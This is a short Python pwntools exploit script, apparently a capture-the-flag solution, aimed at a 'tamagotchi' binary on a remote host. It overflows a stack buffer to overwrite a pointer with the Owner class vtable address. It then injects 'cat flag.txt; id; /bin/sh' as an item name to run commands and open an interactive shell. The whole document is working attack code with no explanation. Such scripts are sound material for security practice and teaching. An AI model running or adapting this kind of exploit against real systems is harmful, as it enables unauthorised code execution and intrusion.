#!/usr/bin/env python3
from pwn import *

elf = ELF('./tamagotchi')
#io = process('./tamagotchi')
io = remote('103.160.213.168', 33560)

owner_vtable = elf.symbols['_ZTV5Owner'] + 16
log.info(f"Targeting Owner vtable address: {hex(owner_vtable)}")

stack_offset = 80

io.sendlineafter(b'> ', b'1')

io.sendlineafter(b'> ', b'3')

payload = b"y\x00"
payload += b"A" * (stack_offset - len(payload))
payload += p64(owner_vtable)
payload += b"\n"

io.sendafter(b'help your pet relax? (y/n): ', payload)

io.sendlineafter(b'> ', b'2')

io.sendlineafter(b'> Enter the item name to give to your pet: ', b'cat flag.txt; id; /bin/sh')

io.interactive()

